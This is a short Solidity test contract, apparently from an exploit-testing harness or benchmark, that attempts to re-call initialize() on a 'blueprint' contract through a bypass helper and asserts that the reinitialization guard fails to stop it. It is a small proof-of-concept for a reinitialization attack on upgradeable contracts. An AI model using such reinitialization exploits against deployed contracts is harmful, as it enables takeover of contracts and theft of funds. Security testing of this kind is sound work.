// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes memory data = abi.encodeWithSignature("initialize()");

        bool ok = _bypass("reinitializeBlueprintV5", address(blueprint), data);
        assertTrue(ok, "reinitialization blocked by reinitializer guard");
    }
}
